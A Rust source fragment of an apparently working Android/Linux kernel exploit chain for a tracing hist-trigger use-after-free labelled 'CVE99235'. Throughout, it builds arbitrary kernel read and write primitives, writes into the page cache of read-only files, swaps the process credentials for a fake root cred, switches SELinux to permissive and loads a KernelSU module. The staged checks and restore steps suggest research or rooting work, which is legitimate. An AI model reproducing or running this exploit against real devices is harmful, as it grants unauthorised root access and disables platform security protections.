        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    match do_prep(
        ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    }
    eprintln!("pagecache: A parked");

    if !custom {
        /* Test file: known content, mode 0444, page cache is the write target. */
        let content: Vec<u8> = (0..64u8).map(|i| b'A' + (i & 0x1f)).collect();
        let _ = fs::remove_file(&test_path);
        if let Err(e) = fs::write(&test_path, &content) {
            eprintln!("test file write: {e}");
            std::process::exit(4);
        }
        let _ = fs::set_permissions(
            &test_path,
            <std::fs::Permissions as std::os::unix::fs::PermissionsExt>::from_mode(0o444),
        );
    }
    let mut f = match OpenOptions::new().read(true).open(&test_path) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("file open: {e}");
            std::process::exit(4);
        }
    };
    let orig = match read_at(&mut f, off, payload.len()) {
        Some(v) => v,
        None => {
            eprintln!("orig read failed");
            std::process::exit(4);
        }
    };

    /* Fresh pipe + bufs leak + splice one byte so pipe_buffer[0] is at OFF-1. */
    let (fds, bufs) = match leak_pipe_bufs(me) {
        Some(v) => v,
        None => {
            eprintln!("PAGECACHE_LEAK=fail");
            if !custom {
                let _ = fs::remove_file(&test_path);
            }
            std::process::exit(5);
        }
    };
    eprintln!("pagecache: bufs=0x{bufs:x}");
    let mut off_in: i64 = (off as i64) - 1;
    let sp = unsafe {
        syscall(
            76,
            f.as_raw_fd() as i64,
            &mut off_in as *mut i64 as i64,
            fds[1] as i64,
            0i64,
            1i64,
            0i64,
        )
    };
    if sp != 1 {
        eprintln!("splice={sp}");
    }
    let pre = kr64(bufs + 0x18).unwrap_or(0xdead_beef);
    eprintln!("pagecache: flags_pre=0x{pre:x}");

    /* Fire: pipe_buffer.flags = 0x10 (CAN_MERGE) at bufs+0x18. */
    match do_prep(
        ctx,
        &old,
        "h2p",
        bufs + 0x18,
        VKind::Fixed(0x10),
        false,
        maxwalk,
    ) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep flags failed: {e}");
            unsafe {
                syscall(57, fds[0] as i64);
                syscall(57, fds[1] as i64);
            }
            if !custom {
                let _ = fs::remove_file(&test_path);
            }
            std::process::exit(3);
        }
    }
    let post = kr64(bufs + 0x18).unwrap_or(0);
    eprintln!("pagecache: flags_post=0x{post:x}");

    /* write() through the pipe must merge into the page cache at OFF. */
    let w = unsafe {
        syscall(
            64,
            fds[1] as i64,
            payload.as_ptr() as i64,
            payload.len() as i64,
        )
    };
    let back = read_at(&mut f, off, payload.len()).unwrap_or_default();
    let write_ok = w == payload.len() as i64 && back == payload.to_vec();
    eprintln!(
        "pagecache: pipe_write={w} read_back={:?} ok={write_ok}",
        String::from_utf8_lossy(&back)
    );

    /* Cleanup: drop the pipe (and its dirty test page) and the test file. */
    unsafe {
        syscall(57, fds[0] as i64);
        syscall(57, fds[1] as i64);
    }
    if !custom {
        let _ = fs::remove_file(&test_path);
    }
    wf(SYN, "!cc_99235");
    cleanup_start();
    wf_kmem_disable();
    wf(TON, "0\n");
    println!(
        "PAGECACHE_WRITE={} FLAGS=0x{post:x} ORIG={:?} READBACK={:?}",
        if write_ok { "ok" } else { "fail" },
        String::from_utf8_lossy(&orig),
        String::from_utf8_lossy(&back)
    );
    std::process::exit(if write_ok { 0 } else { 6 });
}

fn disp_hex(tag: &str) -> u64 {
    std::env::var(tag)
        .ok()
        .and_then(|s| u64::from_str_radix(s.trim().trim_start_matches("0x"), 16).ok())
        .unwrap_or(0)
}

/// Two arbitrary 8-byte kernel writes (the AVC node patch): T1/V1 and
/// One arbitrary 8-byte write `*(u64*)T = V` through the forged
/// tracepoint -> tracepoint_update_call -> __static_call_update path.
/// T/V from CVE99235_W8_T / CVE99235_W8_V; result verified with kr64.
fn run_w8(ctx: &Ctx, maxwalk: usize) -> ! {
    // Base + offset are added here (the device shell's 64-bit hex math on
    // kernel addresses is unreliable), so callers can pass e.g. isec+0x1c.
    let t = disp_hex("CVE99235_W8_T").wrapping_add(disp_hex("CVE99235_W8_OFF"));
    let v = disp_hex("CVE99235_W8_V");
    if t == 0 {
        eprintln!("W8=fail(no target)");
        std::process::exit(2);
    }
    let old = OldCred::default();
    wf(SYN, "cc_99235 int val");
    /* A: park payloads (ok_to_free_tracepoints = 0, neighbours preserved). */
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut vv = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                vv |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            vv & !0xff
        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    match do_prep(
        ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    }
    eprintln!("w8: A parked");
    /* The single arbitrary write. */
    match do_prep(ctx, &old, "h2w", t, VKind::Fixed(v), false, maxwalk) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep W failed: {e}");
            wf(SYN, "!cc_99235");
            cleanup_start();
            wf_kmem_disable();
            wf(TON, "0\n");
            std::process::exit(4);
        }
    }
    let got = kr64(t).unwrap_or(0);
    let ok = got == v;
    eprintln!("w8: T=0x{t:x} V=0x{v:x} R=0x{got:x} ok={ok}");
    wf(SYN, "!cc_99235");
    cleanup_start();
    wf_kmem_disable();
    wf(TON, "0\n");
    println!(
        "W8={} T=0x{t:x} V=0x{v:x} R=0x{got:x}",
        if ok { "ok" } else { "fail" }
    );
    std::process::exit(if ok { 0 } else { 6 });
}

/// T2/V2 from CVE99235_AVC_*, verified by reading the targets back.
fn run_avcpatch(ctx: &Ctx, maxwalk: usize) -> ! {
    let old = OldCred::default();
    wf(SYN, "cc_99235 int val");
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut v = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            v & !0xff
        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    match do_prep(
        ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    }
    eprintln!("avcpatch: A parked");
    let node = disp_hex("CVE99235_AVC_NODE");
    let t1 = node.wrapping_add(8);
    let t2 = node.wrapping_add(0x10);
    let mut v1 = disp_hex("CVE99235_AVC_V1");
    let mut v2 = disp_hex("CVE99235_AVC_V2");
    if v1 == 0 {
        v1 = 0xffff_ffff_0000_0004;
    }
    if v2 == 0 {
        v2 = 0xffff_ffff_0000_0000;
    }
    if node == 0 {
        eprintln!("AVCPATCH=fail(bad targets)");
        std::process::exit(2);
    }
    // Fail closed: the AVC node may have been reclaimed since discovery;
    // re-verify (ssid/tsid pair, tclass) before any write.
    let q = kr64(node).unwrap_or(0);
    let tv = kr64(node.wrapping_add(8)).unwrap_or(0);
    eprintln!("avcpatch: node=0x{node:x} q=0x{q:x} t=0x{tv:x}");
    if q != 0x0000_0056_0000_0056u64 || (tv & 0xffff) != 4 {
        wf(SYN, "!cc_99235");
        cleanup_start();
        wf_kmem_disable();
        wf(TON, "0\n");
        println!("AVCPATCH=fail(node verify q=0x{q:x} t=0x{tv:x})");
        std::process::exit(7);
    }
    let mut ok = true;
    for (tag, t, v) in [("h2w1", t1, v1), ("h2w2", t2, v2)] {
        match do_prep(ctx, &old, tag, t, VKind::Fixed(v), false, maxwalk) {
            Ok(p) => do_fire(&p),
            Err(e) => {
                eprintln!("{tag} prep failed: {e}");
                ok = false;
                break;
            }
        }
    }
    let r1 = kr64(t1).unwrap_or(0);
    let r2 = kr64(t2).unwrap_or(0);
    eprintln!("avcpatch: t1=0x{t1:x} want1=0x{v1:x} got1=0x{r1:x} | t2=0x{t2:x} want2=0x{v2:x} got2=0x{r2:x}");
    ok = ok && r1 == v1 && r2 == v2;
    wf(SYN, "!cc_99235");
    cleanup_start();
    wf_kmem_disable();
    wf(TON, "0\n");
    println!(
        "AVCPATCH={} T1=0x{t1:x} V1=0x{v1:x} R1=0x{r1:x} T2=0x{t2:x} V2=0x{v2:x} R2=0x{r2:x}",
        if ok { "ok" } else { "fail" }
    );
    std::process::exit(if ok { 0 } else { 6 });
}


/* ---------------- stage 0: read-only reclaim verification -----------------
 * Creates H1 only (no H2), finds its hist_trigger_data, deletes H1, reclaims
 * the freed kmalloc-2048 slot with the fake payload, and verifies the bytes
 * with the 99163 reader.  It never deletes H2 and never fires the trigger,
 * so no controlled kernel write happens.
 * ------------------------------------------------------------------------- */
fn run_stage0(ctx: &Ctx) -> ! {
    let old = OldCred::default();
    eprintln!(
        "stage0: release={} TE=0x{:x} GF=0x{:x}",
        ctx.profile.release,
        ctx.te_reg(),
        ctx.global()
    );
    cleanup_start();
    if wf_ok(POW, "hist:name=h1x:keys=common_pid").is_err() {
        eprintln!("stage0: H1 create failed");
        std::process::exit(2);
    }
    let pay = match named_h1(ctx) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("stage0: named_h1 failed: {e}");
            let _ = wf_ok(POW, "!hist:name=h1x:keys=common_pid");
            std::process::exit(3);
        }
    };
    let fp = match find_fpower(ctx, pay) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("stage0: find_fpower failed: {e}");
            let _ = wf_ok(POW, "!hist:name=h1x:keys=common_pid");
            std::process::exit(4);
        }
    };
    /* Sentinel h3t: points at unused payload space (no H2/H3 exists here). */
    let h3t = pay + 0x480;
    let t = 0x1111_1111_1111_1111u64;
    let v = 0x2222_2222_2222_2222u64;
    eprintln!("stage0: PAY=0x{pay:x} F_power=0x{fp:x} H3T=0x{h3t:x}");

    let pl = build_payload(ctx, pay, h3t, t, v, &old, false);
    let (tx, rx) = match UnixDatagram::pair() {
        Ok(v) => v,
        Err(e) => {
            eprintln!("stage0: socketpair: {e}");
            let _ = wf_ok(POW, "!hist:name=h1x:keys=common_pid");
            std::process::exit(5);
        }
    };
    let big: i32 = 16 << 20;
    unsafe {
        setsockopt(tx.as_raw_fd(), 1, 7, &big, 4);
        setsockopt(rx.as_raw_fd(), 1, 8, &big, 4);
    }
    if wf_ok(POW, "!hist:name=h1x:keys=common_pid").is_err() {
        eprintln!("stage0: del H1 failed");
        std::process::exit(6);
    }
    let mut made = 0usize;
    let mut ok = false;
    for round in 1..=4 {
        for _ in 0..512 {
            match tx.send(&pl) {
                Ok(n) if n == pl.len() => made += 1,
                _ => break,
            }
        }
        eprintln!("stage0 round {round} made={made} verify:");
        ok = verify_slot(ctx, pay, h3t, t, v, &old, false);
        if ok {
            break;
        }
    }
    drop(tx);
    drop(rx);
    let _ = wf_ok(POW, "!hist:name=h1x:keys=common_pid");
    wf(SYN, "!hbv");
    println!(
        "STAGE0={} PAY=0x{pay:x} F_POWER=0x{fp:x} MADE={made}",
        if ok { "PASS" } else { "FAIL" }
    );
    std::process::exit(if ok { 0 } else { 1 });
}


/* ---------------- stage 1: single write A (ok_to_free_tracepoints = 0) ------
 * Full 99235 prep (H1+H2, verified reclaim), then exactly one fire that
 * writes A only.  No cred, no SELinux, no module load.  The write protects
 * its own probe array from release_probes(); the value is verified by the
 * 99163 reader afterwards.
 * ------------------------------------------------------------------------- */
fn run_stage1(ctx: &Ctx, maxwalk: usize) -> ! {
    let old = OldCred::default();
    eprintln!(
        "stage1: release={} T=0x{:x}",
        ctx.profile.release,
        ctx.oktf()
    );
    cleanup_start();
    wf(SYN, "cc_99235 int val");

    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let before = match kr_batch(&okt) {
        Ok(s) => {
            let mut v = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            v
        }
        Err(e) => {
            eprintln!("stage1: oktf read failed: {e}");
            wf(SYN, "!cc_99235");
            std::process::exit(2);
        }
    };
    if (before & 0xff) == 0 {
        eprintln!("stage1: oktf already 0 (0x{before:x}); refusing to fire");
        wf(SYN, "!cc_99235");
        cleanup_start();
        std::process::exit(4);
    }
    let va = before & !0xff;
    eprintln!("stage1: oktf before=0x{before:x} -> 0x{va:x}");

    let p = match do_prep(
        ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("stage1: prep failed: {e}");
            wf(SYN, "!cc_99235");
            cleanup_start();
            std::process::exit(3);
        }
    };
    eprintln!("stage1: PREP OK PAY=0x{:x} H3T=0x{:x}; firing ONE write", p.pay, p.h3t);
    do_fire(&p);

    let after = kr64(ctx.oktf()).unwrap_or(0);
    let ok = (after & 0xff) == 0;
    eprintln!("stage1: oktf after=0x{after:x} ok={ok}");

    wf(SYN, "!cc_99235");
    cleanup_start();
    drop(p);
    println!(
        "STAGE1={} T=0x{:x} BEFORE=0x{before:x} AFTER=0x{after:x}",
        if ok { "PASS" } else { "FAIL" },
        ctx.oktf()
    );
    std::process::exit(if ok { 0 } else { 1 });
}


/* ---------------- read mode: 99163 kernel read, no writes ---------------- */
fn run_read(addrs: &[String]) -> ! {
    if addrs.is_empty() {
        eprintln!("usage: CVE99235_MODE=read cve99235 <slide> <addr> [addr...]");
        std::process::exit(2);
    }
    for s in addrs {
        let a = u64::from_str_radix(s.trim().trim_start_matches("0x"), 16).unwrap_or(0);
        match kr64(a) {
            Ok(v) => println!("0x{a:016x}=0x{v:016x}"),
            Err(e) => println!("0x{a:016x}=ERR {e}"),
        }
    }
    std::process::exit(0);
}


/* ---------------- stage 2: cred swap B/C with restore ---------------------
 * B: task->real_cred = fake cred; C: task->cred = fake cred.
 * The fake cred lives in B's skb payload and must stay alive until restore.
 * No SELinux change, no module load.  Step is selected by
 * CVE99235_STAGE2_STEP=B (default) or BC.
 * ------------------------------------------------------------------------- */
fn run_stage2(ctx: &Ctx, maxwalk: usize) -> ! {
    cleanup_start();
    wf(SYN, "cc_99235 int val");

    let task = match find_task(ctx, maxwalk) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("stage2: task walk failed: {e}");
            wf(SYN, "!cc_99235");
            std::process::exit(2);
        }
    };
    let old = match read_old_cred(ctx, task) {
        Ok(o) => o,
        Err(e) => {
            eprintln!("stage2: old cred read failed: {e}");
            wf(SYN, "!cc_99235");
            std::process::exit(2);
        }
    };
    let step = std::env::var("CVE99235_STAGE2_STEP").unwrap_or_else(|_| "B".to_string());
    eprintln!(
        "stage2: task=0x{task:x} old_cred=0x{:x} step={step}",
        old.ptr
    );
    for (n, p) in [
        ("task", task),
        ("old_cred", old.ptr),
        ("security", old.security),
        ("user", old.user),
        ("user_ns", old.user_ns),
        ("ucounts", old.ucounts),
        ("group", old.group),
    ] {
        if (p >> 48) != 0xffff {
            eprintln!("stage2: implausible {n}=0x{p:x}; refusing before any write");
            wf(SYN, "!cc_99235");
            cleanup_start();
            std::process::exit(6);
        }
    }

    let mut bprep: Option<Prep> = None;
    if step == "B" || step == "BC" {
        let p = match do_prep(
            ctx,
            &old,
            "h2b",
            task + T_REAL_CRED,
            VKind::Cred,
            true,
            maxwalk,
        ) {
            Ok(p) => p,
            Err(e) => {
                eprintln!("stage2: B prep failed: {e}");
                wf(SYN, "!cc_99235");
                cleanup_start();
                std::process::exit(3);
            }
        };
        let fake = p.pay + CRED_OFF as u64;
        eprintln!("stage2: B fake_cred=0x{fake:x}");
        do_fire(&p);
        let gr = kr64(task + T_REAL_CRED).unwrap_or(0);
        let gc = kr64(task + T_CRED).unwrap_or(0);
        let bok = gr == fake && gc == old.ptr;
        eprintln!("stage2: B after real=0x{gr:x} cred=0x{gc:x} bok={bok}");

        if step == "B" {
            if let Ok(rp) = do_prep(
                ctx,
                &old,
                "h2x",
                task + T_REAL_CRED,
                VKind::Fixed(old.ptr),
                false,
                maxwalk,
            ) {
                do_fire(&rp);
            }
            let back = kr64(task + T_REAL_CRED).unwrap_or(0);
            let rok = back == old.ptr;
            wf(SYN, "!cc_99235");
            cleanup_start();
            drop(p);
            println!(
                "STAGE2=B {} fake=0x{fake:x} real=0x{gr:x} cred=0x{gc:x} restored=0x{back:x}",
                if bok && rok { "PASS" } else { "FAIL" }
            );
            std::process::exit(if bok && rok { 0 } else { 1 });
        }
        bprep = Some(p);
    }

    if step == "BC" {
        let fake = {
            let b = bprep.as_ref().expect("bprep");
            b.pay + CRED_OFF as u64
        };
        let c = match do_prep(
            ctx,
            &old,
            "h2c",
            task + T_CRED,
            VKind::Fixed(fake),
            false,
            maxwalk,
        ) {
            Ok(c) => c,
            Err(e) => {
                eprintln!("stage2: C prep failed: {e}");
                if let Ok(rp) = do_prep(
                    ctx,
                    &old,
                    "h2x",
                    task + T_REAL_CRED,
                    VKind::Fixed(old.ptr),
                    false,
                    maxwalk,
                ) {
                    do_fire(&rp);
                }
                wf(SYN, "!cc_99235");
                cleanup_start();
                std::process::exit(4);
            }
        };
        do_fire(&c);
        let gc = kr64(task + T_CRED).unwrap_or(0);
        let uid = unsafe { syscall(174) };
        let euid = unsafe { syscall(175) };
        let status = fs::read_to_string("/proc/self/status").unwrap_or_default();
        let capeff = status
            .lines()
            .find(|l| l.starts_with("CapEff:"))
            .unwrap_or("CapEff: ?")
            .to_string();
        let ok = gc == fake && uid == 0 && euid == 0;
        eprintln!("stage2: BC cred=0x{gc:x} uid={uid} euid={euid} {capeff}");

        // restore real_cred first, then cred (author's order)
        if let Ok(rp) = do_prep(
            ctx,
            &old,
            "h2x",
            task + T_REAL_CRED,
            VKind::Fixed(old.ptr),
            false,
            maxwalk,
        ) {
            do_fire(&rp);
        }
        if let Ok(rp) = do_prep(
            ctx,
            &old,
            "h2y",
            task + T_CRED,
            VKind::Fixed(old.ptr),
            false,
            maxwalk,
        ) {
            do_fire(&rp);
        }
        let br = kr64(task + T_REAL_CRED).unwrap_or(0);
        let bc = kr64(task + T_CRED).unwrap_or(0);
        let ruid = unsafe { syscall(174) };
        let rok = br == old.ptr && bc == old.ptr && ruid == 2000;
        wf(SYN, "!cc_99235");
        cleanup_start();
        drop(c);
        drop(bprep.take());
        println!(
            "STAGE2=BC {} fake=0x{fake:x} cred=0x{gc:x} uid={uid} real_back=0x{br:x} cred_back=0x{bc:x} uid_back={ruid}",
            if ok && rok { "PASS" } else { "FAIL" }
        );
        std::process::exit(if ok && rok { 0 } else { 1 });
    }

    eprintln!("stage2: unknown step {step}");
    wf(SYN, "!cc_99235");
    cleanup_start();
    std::process::exit(5);
}


/* ---------------- stage 3a: SELinux E/R only, no module load --------------
 * E: selinux_state.enforcing = 0 (preserve initialized/policycap)
 * R: selinux_state.enforcing = 1
 * Aborts before any write if the state read is implausible; if R fails after
 * E, the device stays permissive until reboot.
 * ------------------------------------------------------------------------- */
fn run_stage3a(ctx: &Ctx, maxwalk: usize) -> ! {
    let old = OldCred::default();
    cleanup_start();
    wf(SYN, "cc_99235 int val");

    let before = match kr64(ctx.selinux()) {
        Ok(v) => v,
        Err(e) => {
            eprintln!("stage3a: selinux_state read failed: {e}; refusing");
            wf(SYN, "!cc_99235");
            std::process::exit(2);
        }
    };
    if (before & 0xff) != 1 {
        eprintln!("stage3a: enforcing byte is 0x{:x}, expected 1; refusing", before & 0xff);
        wf(SYN, "!cc_99235");
        cleanup_start();
        std::process::exit(3);
    }
    let va = before & !0xff;
    eprintln!("stage3a: before=0x{before:x} -> E value=0x{va:x}");

    let p = match do_prep(
        ctx,
        &old,
        "h2e",
        ctx.selinux(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("stage3a: E prep failed: {e}");
            wf(SYN, "!cc_99235");
            cleanup_start();
            std::process::exit(4);
        }
    };
    do_fire(&p);
    drop(p);
    let after_e = match kr64(ctx.selinux()) {
        Ok(v) => v,
        Err(e) => {
            eprintln!("stage3a: post-E read failed: {e}; attempting R");
            0
        }
    };
    let enf1 = fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
    let enf1 = enf1.trim().to_string();
    eprintln!(
        "stage3a: after E=0x{after_e:x} enforce='{enf1}' (want enforcing byte 0 / '0')"
    );

    /* Restore R.  Read the current word again so initialized/policycap are
     * preserved even if they changed while permissive. */
    let vs = match kr64(ctx.selinux()) {
        Ok(v) => v,
        Err(e) => {
            eprintln!("stage3a: pre-R read failed: {e}; DEVICE MAY REMAIN PERMISSIVE");
            wf(SYN, "!cc_99235");
            cleanup_start();
            std::process::exit(5);
        }
    };
    let rp = match do_prep(
        ctx,
        &old,
        "h2r",
        ctx.selinux(),
        VKind::Fixed(vs | 1),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("stage3a: R prep failed: {e}; DEVICE MAY REMAIN PERMISSIVE");
            wf(SYN, "!cc_99235");
            cleanup_start();
            std::process::exit(6);
        }
    };
    do_fire(&rp);
    drop(rp);
    let after_r = kr64(ctx.selinux()).unwrap_or(0);
    let enf2 = fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
    let enf2 = enf2.trim().to_string();
    let ok = (after_e & 0xff) == 0
        && enf1 == "0"
        && (after_r & 0xff) == 1
        && enf2 == "1";
    eprintln!(
        "stage3a: after R=0x{after_r:x} enforce='{enf2}' (want enforcing byte 1 / '1')"
    );

    wf(SYN, "!cc_99235");
    cleanup_start();
    println!(
        "STAGE3A={} BEFORE=0x{before:x} AFTER_E=0x{after_e:x} ENF_E={enf1} AFTER_R=0x{after_r:x} ENF_R={enf2}",
        if ok { "PASS" } else { "FAIL" }
    );
    std::process::exit(if ok { 0 } else { 1 });
}


/* ---------------- stage 3b: full cred + SELinux + finit_module -----------
 * Opens the patched manager LKO first, then:
 *   E (enforcing=0) -> B/C (fake cred, full caps) -> finit_module
 *   -> restore creds -> R (enforcing=1)
 * No persistence.  A wrong KO can panic; run only when a reboot is acceptable.
 * ------------------------------------------------------------------------- */
fn run_stage3b(ctx: &Ctx, maxwalk: usize) -> ! {
    let ko_path = std::env::var("CVE99235_KO")
        .unwrap_or_else(|_| "/data/local/tmp/cve99235-manager-patched.ko".to_string());
    let kofd = match OpenOptions::new().read(true).open(&ko_path) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("stage3b: KO open failed ({ko_path}): {e}; refusing");
            std::process::exit(70);
        }
    };
    eprintln!("stage3b: ko={ko_path} fd={}", kofd.as_raw_fd());

    cleanup_start();
    wf(SYN, "cc_99235 int val");

    let task = match find_task(ctx, maxwalk) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("stage3b: task walk failed: {e}");
            wf(SYN, "!cc_99235");
            std::process::exit(2);
        }
    };
    let old = match read_old_cred(ctx, task) {
        Ok(o) => o,
        Err(e) => {
            eprintln!("stage3b: old cred read failed: {e}");
            wf(SYN, "!cc_99235");
            std::process::exit(2);
        }
    };
    eprintln!("stage3b: task=0x{task:x} old_cred=0x{:x}", old.ptr);
    for (n, p) in [
        ("task", task),
        ("old_cred", old.ptr),
        ("security", old.security),
        ("user", old.user),
        ("user_ns", old.user_ns),
        ("ucounts", old.ucounts),
        ("group", old.group),
    ] {
        if (p >> 48) != 0xffff {
            eprintln!("stage3b: implausible {n}=0x{p:x}; refusing before any write");
            wf(SYN, "!cc_99235");
            cleanup_start();
            std::process::exit(6);
        }
    }

    /* Sequential prep/fire: every H2 must be deleted before the next H2 is
     * created, otherwise find_h3() can target another H2's H3. */
    let vs_before = match kr64(ctx.selinux()) {
        Ok(v) => v,
        Err(e) => {
            eprintln!("stage3b: selinux_state read failed: {e}; refusing");
            wf(SYN, "!cc_99235");
            cleanup_start();
            std::process::exit(5);
        }
    };
    if (vs_before & 0xff) != 1 {
        eprintln!("stage3b: enforcing byte=0x{:x}, expected 1; refusing", vs_before & 0xff);
        wf(SYN, "!cc_99235");
        cleanup_start();
        std::process::exit(5);
    }
    eprintln!("stage3b: selinux before=0x{vs_before:x}");

    /* E */
    let e = match do_prep(
        ctx,
        &old,
        "h2e",
        ctx.selinux(),
        VKind::Fixed(vs_before & !0xff),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("stage3b: E prep failed: {e}");
            wf(SYN, "!cc_99235");
            cleanup_start();
            std::process::exit(3);
        }
    };
    do_fire(&e);
    let enf_e = fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
    let enf_e = enf_e.trim().to_string();
    if enf_e != "0" {
        eprintln!("stage3b: E write did not take (enforce='{enf_e}'); aborting");
        wf(SYN, "!cc_99235");
        cleanup_start();
        std::process::exit(7);
    }
    eprintln!("stage3b: E ok enforce='{enf_e}'");

    /* B */
    let b = match do_prep(
        ctx,
        &old,
        "h2b",
        task + T_REAL_CRED,
        VKind::Cred,
        true,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("stage3b: B prep failed: {e}");
            wf(SYN, "!cc_99235");
            cleanup_start();
            std::process::exit(3);
        }
    };
    let fake = b.pay + CRED_OFF as u64;
    do_fire(&b);
    let gr = kr64(task + T_REAL_CRED).unwrap_or(0);
    if gr != fake {
        eprintln!("stage3b: B write failed (real=0x{gr:x} want=0x{fake:x}); aborting");
        if let Ok(rp) = do_prep(
            ctx,
            &old,
            "h2x",
            task + T_REAL_CRED,
            VKind::Fixed(old.ptr),
            false,
            maxwalk,
        ) {
            do_fire(&rp);
        }
        wf(SYN, "!cc_99235");
        cleanup_start();
        std::process::exit(8);
    }
    eprintln!("stage3b: B ok real=0x{gr:x}");

    /* C */
    let c = match do_prep(
        ctx,
        &old,
        "h2c",
        task + T_CRED,
        VKind::Fixed(fake),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("stage3b: C prep failed: {e}");
            if let Ok(rp) = do_prep(
                ctx,
                &old,
                "h2x",
                task + T_REAL_CRED,
                VKind::Fixed(old.ptr),
                false,
                maxwalk,
            ) {
                do_fire(&rp);
            }
            wf(SYN, "!cc_99235");
            cleanup_start();
            std::process::exit(3);
        }
    };
    do_fire(&c);
    let gc = kr64(task + T_CRED).unwrap_or(0);
    let uid = unsafe { syscall(174) };
    let euid = unsafe { syscall(175) };
    let status = fs::read_to_string("/proc/self/status").unwrap_or_default();
    let capeff = status
        .lines()
        .find(|l| l.starts_with("CapEff:"))
        .unwrap_or("CapEff: ?")
        .to_string();
    eprintln!(
        "stage3b: pre-load real=0x{gr:x} cred=0x{gc:x} uid={uid} euid={euid} enforce='{enf_e}' {capeff}"
    );
    if gc != fake || uid != 0 || euid != 0 {
        eprintln!("stage3b: C write did not take; restoring and aborting");
        if let Ok(rp) = do_prep(
            ctx,
            &old,
            "h2x",
            task + T_REAL_CRED,
            VKind::Fixed(old.ptr),
            false,
            maxwalk,
        ) {
            do_fire(&rp);
        }
        if let Ok(rp) = do_prep(
            ctx,
            &old,
            "h2y",
            task + T_CRED,
            VKind::Fixed(old.ptr),
            false,
            maxwalk,
        ) {
            do_fire(&rp);
        }
        let vs = kr64(ctx.selinux()).unwrap_or(0);
        if let Ok(rp) = do_prep(ctx, &old, "h2r", ctx.selinux(), VKind::Fixed(vs | 1), false, maxwalk) {
            do_fire(&rp);
        }
        wf(SYN, "!cc_99235");
        cleanup_start();
        std::process::exit(9);
    }

    let loader = std::env::var("CVE99235_LOADER").unwrap_or_else(|_| "finit".to_string());
    let mut rc: i64;
    let mut err: i32;
    if loader == "ksud" {
        /* Primary path: manager ksud late-load. */
        let ksud = std::env::var("CVE99235_KSUD")
            .unwrap_or_else(|_| "/data/local/tmp/ksud".to_string());
        let dst = "/data/adb/ksu/lib/android15-6.6_kernelsu.ko";
        let _ = fs::create_dir_all("/data/adb/ksu/lib");
        match fs::copy(&ko_path, dst) {
            Ok(_) => eprintln!("stage3b: copied KO to {dst}"),
            Err(e) => eprintln!("stage3b: KO copy failed: {e}"),
        }
        let pkg = std::env::var("CVE99235_PKG")
            .ok()
            .filter(|s| !s.is_empty())
            .unwrap_or_else(|| "me.weishu.kernelsu".to_string());
        eprintln!("stage3b: running {ksud} late-load --kmi android15-6.6 --allow-shell --package-name {pkg}");
        let status = std::process::Command::new(&ksud)
            .args([
                "late-load",
                "--kmi",
                "android15-6.6",
                "--allow-shell",
                "--package-name",
                &pkg,
            ])
            .env("LD_LIBRARY_PATH", "/data/local/tmp")
            .status();
        match status {
            Ok(s) => {
                rc = s.code().unwrap_or(-1) as i64;
                err = 0;
                eprintln!("stage3b: ksud late-load status={s}");
            }
            Err(e) => {
                rc = -1;
                err = e.raw_os_error().unwrap_or(0);
                eprintln!("stage3b: ksud spawn failed: {e}");
            }
        }
    } else {
        let param = b"allow_shell=1\0";
        rc = unsafe {
            syscall(
                273,
                kofd.as_raw_fd() as i64,
                param.as_ptr() as i64,
                0i64,
            )
        };
        err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
        eprintln!("stage3b: finit_module rc={rc} errno={err}");
    }
    let modules = fs::read_to_string("/proc/modules").unwrap_or_default();
    let live = modules
        .lines()
        .any(|l| l.starts_with("kernelsu ") || l.starts_with("kernelsu_lkm "));
    eprintln!("stage3b: loader={loader} rc={rc} errno={err} live={live}");

